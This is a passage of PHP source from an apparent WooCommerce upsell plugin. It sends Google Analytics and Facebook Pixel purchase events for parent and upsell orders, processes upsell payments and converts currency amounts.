			'order_total_tax'      => $order_total_tax,
			'order_total_shipping' => $total_shipping,
		);

		$transaction_data = array(
			'id'          => esc_js( $order->get_order_number() ),
			'affiliation' => esc_js( get_bloginfo( 'name' ) ),
			'revenue'     => esc_js( $order_total ),
			'tax'         => esc_js( $order_total_tax ),
			'shipping'    => esc_js( $total_shipping ),
			'coupon'      => $coupons_list,
			'currency'    => get_woocommerce_currency(),
			'label'       => 'Parent Purchase',
		);

		// Add Transaction data json.
		wc_enqueue_js( 'wps_upsell_ga_td=' . wp_json_encode( $transaction_data ) . ';' );

		$ga_purchase_js = '
                 var items = [];
                //set local currencies
            gtag("set", {"currency": wps_upsell_ga_td.currency});
            for(var p_item in wps_upsell_ga_pd){
                items.push({
                    "id": wps_upsell_ga_pd[p_item].p_sku,
                    "name": wps_upsell_ga_pd[p_item].p_name, 
                    "category": wps_upsell_ga_pd[p_item].p_cat,
                    "price": wps_upsell_ga_pd[p_item].p_price,
                    "quantity": wps_upsell_ga_pd[p_item].p_qty,
                });
               
            }
            gtag("event", "purchase", {
                "transaction_id":wps_upsell_ga_td.id,
                "affiliation": wps_upsell_ga_td.affiliation,
                "value":wps_upsell_ga_td.revenue,
                "tax": wps_upsell_ga_td.tax,
                "shipping": wps_upsell_ga_td.shipping,
                "coupon": wps_upsell_ga_td.coupon,
                "event_category": "ecommerce",
                "event_label": wps_upsell_ga_td.label,
                "non_interaction": true,
                "items":items
            });
        ';

		wc_enqueue_js( $ga_purchase_js );

		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_wps_upsell_ga_parent_tracked', $upsell_ga_parent_tracked_data );
	}


	/**
	 * Facebook Pixel Purchase Event for Parent Order.
	 *
	 * @since    3.0.0
	 */
	public function add_fb_pixel_purchase_event_for_parent_order() {
		$order_key = isset( $_GET['ocuf_ok'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) ) : '';

		$order_id = wc_get_order_id_by_order_key( $order_key );

		// Process once and only for Upsells.
		if ( empty( $order_id ) || ! wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, 'wps_upsell_order_started', true ) === true || ! empty( wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_upsell_fbp_parent_tracked', true ) ) || wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_upsell_fbp_tracked', true ) === true ) {

			return;
		}

		$order = wc_get_order( $order_id );

		if ( empty( $order ) ) {

			return;
		}

		// Only for those payment gateways with which Parent Order is Secured.
		$payment_method = $order->get_payment_method();

		$gateways_with_parent_secured = wps_upsell_lite_payment_gateways_with_parent_secured_funnel_builder();

		if ( ! in_array( $payment_method, $gateways_with_parent_secured, true ) ) {

			return;
		}

		// Start Tracking handling.

		$order_total = $order->get_total() ? $order->get_total() : 0;

		$content_type = 'product';
		$product_ids  = array();

		foreach ( $order->get_items() as $item ) {
			$product = wc_get_product( $item['product_id'] );

			$product_ids[] = $product->get_id();

			if ( $product->get_type() === 'variable' ) {
				$content_type = 'product_group';
			}
		}

		$params = array(
			'content_ids'  => wp_json_encode( $product_ids ),
			'content_type' => $content_type,
			'value'        => $order_total,
			'currency'     => get_woocommerce_currency(),
		);

		// Same event id as the server-side event, so Meta counts the purchase once.
		$fb_purchase_js = sprintf( "fbq('%s', '%s', %s, %s);", 'track', 'Purchase', wp_json_encode( $params, JSON_PRETTY_PRINT | JSON_FORCE_OBJECT ), wp_json_encode( array( 'eventID' => 'wps_order_' . $order_id ) ) );

		wc_enqueue_js( $fb_purchase_js );

		$upsell_fb_pixel_parent_tracked_data = array(
			'order_total' => $order_total,
		);

		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_wps_upsell_fbp_parent_tracked', $upsell_fb_pixel_parent_tracked_data );
	}


	/**
	 * GA and FB Pixel Purchase Event - Track Order on Thankyou page.
	 *
	 * @param mixed $order_id order id.
	 * @since    3.0.0
	 */
	public function ga_and_fb_pixel_purchase_event( $order_id = '' ) {

		$upsell_analytics_options = get_option( 'wps_upsell_analytics_configuration', array() );

		$ga_analytics_config = ! empty( $upsell_analytics_options['google-analytics'] ) ? $upsell_analytics_options['google-analytics'] : array();
		$fb_pixel_config     = ! empty( $upsell_analytics_options['facebook-pixel'] ) ? $upsell_analytics_options['facebook-pixel'] : array();

		$add_ga_purchase_event       = false;
		$add_fb_pixel_purchase_event = false;

		if ( ! empty( $ga_analytics_config['enable_purchase_event'] ) && 'yes' === $ga_analytics_config['enable_purchase_event'] ) {

			$add_ga_purchase_event = true;
		}

		if ( ! empty( $fb_pixel_config['enable_purchase_event'] ) && 'yes' === $fb_pixel_config['enable_purchase_event'] ) {

			$add_fb_pixel_purchase_event = true;
		}

		if ( $add_ga_purchase_event ) :

			$this->add_ga_purchase_event( $order_id );

		endif;

		if ( $add_fb_pixel_purchase_event ) :

			$this->add_fb_pixel_purchase_event( $order_id );

		endif;
	}


	/**
	 * Google Analyics Purchase Event for Parent Order.
	 *
	 * @param string $order_id order id.
	 *
	 * @since    3.0.0
	 */
	public function add_ga_purchase_event( $order_id = '' ) {

		if ( empty( $order_id ) || wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_upsell_ga_tracked', true ) === 1 ) {

			return;
		}

		$order = wc_get_order( $order_id );

		if ( empty( $order ) ) {

			return;
		}

		// Start Tracking handling.

		global $woocommerce;

		// Get Coupon Codes.
		$coupons_list = '';

		if ( version_compare( $woocommerce->version, '3.7', '>' ) ) {

			if ( $order->get_coupon_codes() ) {

				$coupons_count = count( $order->get_coupon_codes() );
				$i             = 1;

				foreach ( $order->get_coupon_codes() as $coupon ) {

					$coupons_list .= $coupon;
					if ( $i < $coupons_count ) {
						$coupons_list .= ', ';
					}
					$i++;
				}
			}
		} elseif ( $order->get_used_coupons() ) {

			$coupons_count = count( $order->get_used_coupons() );
			$i             = 1;

			foreach ( $order->get_used_coupons() as $coupon ) {

				$coupons_list .= $coupon;
				if ( $i < $coupons_count ) {
					$coupons_list .= ', ';
				}
				$i++;
			}
		}

		$upsell_ga_parent_tracked      = false;
		$upsell_ga_parent_tracked_data = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_upsell_ga_parent_tracked', true );

		if ( ! empty( $upsell_ga_parent_tracked_data ) && is_array( $upsell_ga_parent_tracked_data ) ) {

			$upsell_ga_parent_tracked = true;
			$upsell_purchase          = false;
		}

		// All Order items.
		$order_items = $order->get_items();

		if ( ! empty( $order_items ) && is_array( $order_items ) ) {

			foreach ( $order_items as $item_id => $item ) {

				// When Parent Order is already tracked.
				if ( $upsell_ga_parent_tracked ) {

					// If not Upsell Purchase Item then Continue. So this loop will only add Upsell items if Parent Order is already tracked.
					if ( empty( $item->get_meta( 'is_upsell_purchase' ) ) ) {

						continue;
					}

					// Did not continue means there is an Upsell item.
					$upsell_purchase = true;
				}

				$_product = $item->get_product();

				if ( isset( $_product->variation_data ) ) {

					$categories = esc_js( wc_get_formatted_variation( $_product->get_variation_attributes(), true ) );
				} else {

					$out = array();

					$categories = get_the_terms( $_product->get_id(), 'product_cat' );

					if ( $categories ) {

						foreach ( $categories as $category ) {

							$out[] = $category->name;
						}
					}

					$categories = esc_js( join( ',', $out ) );
				}

				$product_data[ get_permalink( $_product->get_id() ) ] = array(
					'p_id'    => esc_html( $_product->get_id() ),
					'p_sku'   => esc_js( $_product->get_sku() ? $_product->get_sku() : $_product->get_id() ),
					'p_name'  => html_entity_decode( $_product->get_title() ),
					'p_price' => esc_js( $order->get_item_total( $item ) ),
					'p_cat'   => $categories,
					'p_qty'   => esc_js( $item['qty'] ),
				);
			}

			if ( ! empty( $product_data ) ) {

				// Add Product data json.
				wc_enqueue_js( 'wps_upsell_ga_pd=' . wp_json_encode( $product_data ) . ';' );
			}
		}

		// When Parent Order is already tracked.
		if ( $upsell_ga_parent_tracked ) {

			// No Upsell Items so return as no need to send any data to GA as it's already tracked.
			if ( false === $upsell_purchase ) {

				wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_wps_upsell_ga_tracked', 1 );
				return;
			}
		}

		// Get Shipping total.
		$total_shipping = $order->get_total_shipping();

		$order_total     = $order->get_total();
		$order_total_tax = $order->get_total_tax();

		$transaction_data = array(
			'id'          => esc_js( $order->get_order_number() ),
			'affiliation' => esc_js( get_bloginfo( 'name' ) ),
			'revenue'     => esc_js( $order_total ),
			'tax'         => esc_js( $order_total_tax ),
			'shipping'    => esc_js( $total_shipping ),
			'coupon'      => $coupons_list,
			'currency'    => get_woocommerce_currency(),
			'label'       => 'Purchase',

		);

		// When Parent Order is already tracked.
		if ( $upsell_ga_parent_tracked ) {

			$parent_order_total          = ! empty( $upsell_ga_parent_tracked_data['order_total'] ) ? $upsell_ga_parent_tracked_data['order_total'] : 0;
			$parent_order_total_tax      = ! empty( $upsell_ga_parent_tracked_data['order_total_tax'] ) ? $upsell_ga_parent_tracked_data['order_total_tax'] : 0;
			$parent_order_total_shipping = ! empty( $upsell_ga_parent_tracked_data['order_total_shipping'] ) ? $upsell_ga_parent_tracked_data['order_total_shipping'] : 0;

			$current_order_total          = $order_total - $parent_order_total;
			$current_order_total_tax      = $order_total_tax - $parent_order_total_tax;
			$current_order_total_shipping = $total_shipping - $parent_order_total_shipping;

			$transaction_data = array(
				'id'          => esc_js( $order->get_order_number() ),
				'affiliation' => esc_js( get_bloginfo( 'name' ) ),
				'revenue'     => esc_js( $current_order_total ),
				'tax'         => esc_js( $current_order_total_tax ),
				'shipping'    => esc_js( $current_order_total_shipping ),
				'currency'    => get_woocommerce_currency(),
				'label'       => 'Upsell Purchase',
			);
		}

		// Add Transaction data json.
		wc_enqueue_js( 'wps_upsell_ga_td=' . wp_json_encode( $transaction_data ) . ';' );

		$ga_purchase_js = '
                 var items = [];
                //set local currencies
            gtag("set", {"currency": wps_upsell_ga_td.currency});
            for(var p_item in wps_upsell_ga_pd){
                items.push({
                    "id": wps_upsell_ga_pd[p_item].p_sku,
                    "name": wps_upsell_ga_pd[p_item].p_name, 
                    "category": wps_upsell_ga_pd[p_item].p_cat,
                    "price": wps_upsell_ga_pd[p_item].p_price,
                    "quantity": wps_upsell_ga_pd[p_item].p_qty,
                });
               
            }
            gtag("event", "purchase", {
                "transaction_id":wps_upsell_ga_td.id,
                "affiliation": wps_upsell_ga_td.affiliation,
                "value":wps_upsell_ga_td.revenue,
                "tax": wps_upsell_ga_td.tax,
                "shipping": wps_upsell_ga_td.shipping,
                "coupon": wps_upsell_ga_td.coupon,
                "event_category": "ecommerce",
                "event_label": wps_upsell_ga_td.label,
                "non_interaction": true,
                "items":items
            });
        ';

		wc_enqueue_js( $ga_purchase_js );

		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_wps_upsell_ga_tracked', 1 );
	}



	/**
	 * Facebook Pixel Purchase Event.
	 *
	 * @param string $order_id order id.
	 *
	 * @since    3.0.0
	 */
	public function add_fb_pixel_purchase_event( $order_id = '' ) {

		if ( empty( $order_id ) || true === wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_upsell_fbp_tracked', true ) ) {

			return;
		}

		$order = wc_get_order( $order_id );

		if ( empty( $order ) ) {

			return;
		}

		// Start Tracking handling.

		$order_total = $order->get_total() ? $order->get_total() : 0;

		$content_type = 'product';
		$product_ids  = array();

		$upsell_fb_pixel_parent_tracked      = false;
		$upsell_fb_pixel_parent_tracked_data = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_upsell_fbp_parent_tracked', true );

		if ( ! empty( $upsell_fb_pixel_parent_tracked_data ) && is_array( $upsell_fb_pixel_parent_tracked_data ) ) {

			$upsell_fb_pixel_parent_tracked = true;
			$upsell_purchase                = false;
		}

		foreach ( $order->get_items() as $item_id => $item ) {

			// When Parent Order is already tracked.
			if ( $upsell_fb_pixel_parent_tracked ) {

				// If not Upsell Purchase Item then Continue.
				if ( empty( $item->get_meta( 'is_upsell_purchase' ) ) ) {

					continue;
				}

				// Did not continue means there is an Upsell item.
				$upsell_purchase = true;
			}

			$product = wc_get_product( $item['product_id'] );

			$product_ids[] = $product->get_id();

			if ( $product->get_type() === 'variable' ) {
				$content_type = 'product_group';
			}
		}

		// When Parent Order is already tracked.
		if ( $upsell_fb_pixel_parent_tracked ) {

			// No Upsell Items so return as no need to send any data.
			if ( false === $upsell_purchase ) {

				wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_wps_upsell_fbp_tracked', true );
				return;
			}
		}

		// When Parent Order is already tracked.
		if ( $upsell_fb_pixel_parent_tracked ) {

			$parent_order_total = ! empty( $upsell_fb_pixel_parent_tracked_data['order_total'] ) ? $upsell_fb_pixel_parent_tracked_data['order_total'] : 0;

			$order_total = $order_total - $parent_order_total;

			$params = array(
				'content_ids'  => wp_json_encode( $product_ids ),
				'content_type' => $content_type,
				'value'        => $order_total,
				'currency'     => get_woocommerce_currency(),
			);
		} else {

			$params = array(
				'content_ids'  => wp_json_encode( $product_ids ),
				'content_type' => $content_type,
				'value'        => $order_total,
				'currency'     => get_woocommerce_currency(),
			);
		}

		// Same event id as the server-side event, so Meta counts the purchase once.
		$fb_purchase_js = sprintf( "fbq('%s', '%s', %s, %s);", 'track', 'Purchase', wp_json_encode( $params, JSON_PRETTY_PRINT | JSON_FORCE_OBJECT ), wp_json_encode( array( 'eventID' => 'wps_order_' . $order_id . ( $upsell_fb_pixel_parent_tracked ? '_upsell_1' : '' ) ) ) );

		wc_enqueue_js( $fb_purchase_js );

		wps_wocfo_hpos_update_meta_data_funnel_builder( $order_id, '_wps_upsell_fbp_tracked', true );
	}


	/**
	 * Compatibility for Enhanced Ecommerce Google Analytics Plugin by Tatvic.
	 * Remove plugin's Purchase Event from Thankyou page when
	 * Upsell Purchase is enabled.
	 *
	 * @since    3.0.0
	 */
	public function upsell_ga_compatibility_for_eega() {
		if ( ! class_exists( 'Enhanced_Ecommerce_Google_Analytics' ) ) {

			return;
		}

		$upsell_analytics_options = get_option( 'wps_upsell_analytics_configuration', array() );

		$ga_analytics_config = ! empty( $upsell_analytics_options['google-analytics'] ) ? $upsell_analytics_options['google-analytics'] : array();

		$add_ga_purchase_event = false;

		if ( ! empty( $ga_analytics_config['enable_purchase_event'] ) && 'yes' === $ga_analytics_config['enable_purchase_event'] ) {

			$add_ga_purchase_event = true;
		}

		// Only when Upsell Purchase is enabled.
		if ( $add_ga_purchase_event ) {

			global $wp_filter;

			foreach ( $wp_filter['woocommerce_thankyou']->callbacks as $key => $plugin_cbs ) {

				// Only remove the one with default priority.
				if ( 10 !== $key ) {

					continue;
				}

				foreach ( $plugin_cbs as $cb_key => $cb_obj ) {

					if ( isset( $cb_obj['function'] ) && is_array( $cb_obj['function'] ) ) {

						// Check if the current object belongs to the class.
						if ( is_a( $cb_obj['function']['0'], 'Enhanced_Ecommerce_Google_Analytics_Public' ) ) {

							$enhanced_ecommerce_google_analytics = $cb_obj['function']['0'];

							remove_action( 'woocommerce_thankyou', array( $enhanced_ecommerce_google_analytics, 'ecommerce_tracking_code' ) );

							break 2;
						}
					}
				}
			}
		}
	}



	/**
	 * Compatibility for Facebook for WooCommerce plugin.
	 * Remove plugin's Purchase Event from Thankyou page when
	 * Upsell Purchase is enabled.
	 *
	 * @since    3.0.0
	 */
	public function upsell_fbp_compatibility_for_ffw() {
		if ( ! class_exists( 'WC_Facebookcommerce_EventsTracker' ) ) {

			return;
		}

		$wc_integrations = WC()->integrations->get_integrations();

		if ( isset( $wc_integrations['facebookcommerce'] ) && $wc_integrations['facebookcommerce'] instanceof WC_Facebookcommerce_Integration ) {

			$upsell_analytics_options = get_option( 'wps_upsell_analytics_configuration', array() );

			$fb_pixel_config = ! empty( $upsell_analytics_options['facebook-pixel'] ) ? $upsell_analytics_options['facebook-pixel'] : array();

			$add_fb_pixel_purchase_event = false;

			if ( ! empty( $fb_pixel_config['enable_purchase_event'] ) && 'yes' === $fb_pixel_config['enable_purchase_event'] ) {

				$add_fb_pixel_purchase_event = true;
			}

			if ( $add_fb_pixel_purchase_event ) {

				// For Facebook for WooCommerce plugin version >= 1.1.0.
				remove_action( 'woocommerce_thankyou', array( $wc_integrations['facebookcommerce']->events_tracker, 'inject_purchase_event' ), 40 );
			}
		}
	}

	/**
	 * Add custom nonce for checkout field.
	 *
	 * @return void
	 */
	public function wps_upsell_add_nonce_field_at_checkout() {
		wp_nonce_field( 'checkout_order_processed_nonce', 'checkout_order_processed_nonce' );
	}


	/**
	 * Expire further Offers Order meta value.
	 *
	 * @param mixed $order_id order id.
	 * @since    3.0.0
	 */
	private function expire_further_offers( $order_id = 0 ) {

		$expire_further_offers = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_wps_upsell_expire_further_offers', true );

		if ( ! empty( $expire_further_offers ) ) {

			return true;
		} else {

			return false;
		}
	}

	/**
	 * Process Payment for Upsell order.
	 *
	 * @since    1.0.0
	 * @param    int $order_id    Order ID.
	 */
	public function upsell_order_final_payment( $order_id = '' ) {

		if ( empty( $order_id ) ) {

			return false;
		}
		$order = new WC_Order( $order_id );
		$shipping_price_order = 0;
		if ( ! empty( $order ) ) {
			$shipping_price_order = floatval( wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, 'wps_upsell_simple_shipping_product_', true ) );
		}

		if ( 0 != $shipping_price_order && ! empty( $shipping_price_order ) ) {
			$item_ship = new WC_Order_Item_Shipping();
			$item_ship->set_name( 'Upsell shipping' );
			$item_ship->set_total( $shipping_price_order );
			// Add Shipping item to the order.
			$order->add_item( $item_ship );
			$order->calculate_totals();
		}

		global $woocommerce;

		$gateways = $woocommerce->payment_gateways->get_available_payment_gateways();

		$payment_method = $order->get_payment_method();

		if ( 'stripe_cc' === $payment_method ) {
			$_POST = wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, '_post_data', true );

			$available_gateways = WC()->payment_gateways->get_available_payment_gateways();
			$stripe_class = $available_gateways[ $payment_method ];
			$payment_result = $stripe_class->process_payment( $order_id, false, true );

			return $payment_result;
		} else {
			// For cron - Payment initialized.
			wps_wocfo_hpos_delete_meta_data_funnel_builder( $order_id, 'wps_ocufp_upsell_initialized' );
			$result = '';
			$payment_method = $order->get_payment_method();

			if ( ! empty( $payment_method ) ) {

				$result = $gateways[ $payment_method ]->process_payment( $order_id, 'true' );
			}
			if ( ! empty( $result ) ) {
				$thankyou_url = wc_get_endpoint_url(
					'order-received',
					$order_id,
					wc_get_checkout_url()
				);

				$thankyou_url = add_query_arg( 'key', $order->get_order_key(), $thankyou_url );
				$result['redirect'] = $thankyou_url;
			}

			wc_reduce_stock_levels( $order_id );
			return $result;
		}
	}


	/**
	 * Fucntion to convert different currency according to base price.
	 *
	 * @param string $price price.
	 * @return int
	 */
	public function wps_ubo_convert_diffrent_currency_base_price_callback( $price ) {
		if ( class_exists( 'WOOCS' ) && ! empty( $GLOBALS['WOOCS'] ) ) {
			$w_o_o_c_s = $GLOBALS['WOOCS'];
			$amount = 0;

			if ( $w_o_o_c_s->is_multiple_allowed ) {
				$currrent = $w_o_o_c_s->current_currency;
				if ( $currrent != $w_o_o_c_s->default_currency ) {

					$currencies = $w_o_o_c_s->get_currencies();
					$rate       = $currencies[ $currrent ]['rate'];
					$amount     = $price / $rate;

					return round( $amount, 2 );
				} else {
					return round( $price, 2 );
				}
			}
		}
		return round( $price, 2 );
	}

	// End of class.
}
